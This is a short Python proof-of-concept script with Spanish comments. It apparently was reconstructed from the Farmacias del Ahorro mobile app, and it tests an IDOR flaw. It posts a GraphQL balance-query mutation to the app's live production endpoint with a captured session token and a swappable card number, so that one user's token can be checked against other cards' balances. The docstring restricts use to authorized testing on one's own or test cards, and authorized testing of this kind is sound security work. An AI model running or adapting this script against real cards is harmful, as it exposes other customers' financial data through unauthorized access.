#!/usr/bin/env python3
"""
PoC - consulta de saldo del Monedero del Ahorro (Farmacias del Ahorro app)

Reconstruido por analisis estatico de libapp.so (binario Dart/Flutter) de la
version 9.14.2 de la app. Uso previsto: pruebas de seguridad AUTORIZADAS sobre
cuentas/tarjetas propias o de prueba. NO usar contra tarjetas de terceros sin
autorizacion explicita - eso seria acceso no autorizado a datos financieros.

Antes de correrlo:
  1. Reemplaza BEARER_TOKEN con un token de sesion real (capturado de tu propia
     sesion logueada en la app, ej. con HTTP Toolkit/Burp/mitmproxy).
  2. Reemplaza CARD_NUMBER con el numero de tu propia tarjeta Monedero del
     Ahorro (para la prueba "control": deberia regresar tu propio saldo).
  3. Para probar el IDOR, corre el script una segunda vez cambiando SOLO
     CARD_NUMBER por el de otra tarjeta de PRUEBA (no de un tercero real) y
     compara si el backend devuelve datos igual, o si rechaza la peticion.

pip install requests
"""

import json
import requests

GRAPHQL_URL = "https://fdafastapiprod.omni.pro/graphql"

BEARER_TOKEN = "PON_AQUI_TU_TOKEN_DE_SESION"
CARD_NUMBER = "PON_AQUI_EL_NUMERO_DE_TARJETA_A_PROBAR"

QUERY_TEMPLATE = (
    "mutation {{\n"
    "    getBalanceCard(input:\n"
    "     {{\n"
    "        card:\"{card}\"\n"
    "        }}\n"
    "    )\n"
    "    {{\n"
    "        transaction_id\n"
    "        card\n"
    "        card_balance\n"
    "        card_balance_detail1\n"
    "        card_balance_detail2\n"
    "        operation_date\n"
    "        error_id\n"
    "        message\n"
    "    }}\n"
    "}}"
)


def consultar_balance(card_number: str, token: str) -> requests.Response:
    headers = {
        "Content-Type": "application/json; charset=UTF-8",
        "Authorization": f"Bearer {token}",
    }
    body = {"query": QUERY_TEMPLATE.format(card=card_number)}

    print("--- Request ---")
    print("POST", GRAPHQL_URL)
    print("Headers:", json.dumps(headers, indent=2))
    print("Body:", json.dumps(body, indent=2, ensure_ascii=False))

    resp = requests.post(GRAPHQL_URL, headers=headers, json=body, timeout=15)
    return resp


if __name__ == "__main__":
    r = consultar_balance(CARD_NUMBER, BEARER_TOKEN)
    print("\n--- Response ---")
    print("Status:", r.status_code)
    try:
        print(json.dumps(r.json(), indent=2, ensure_ascii=False))
    except ValueError:
        print(r.text)
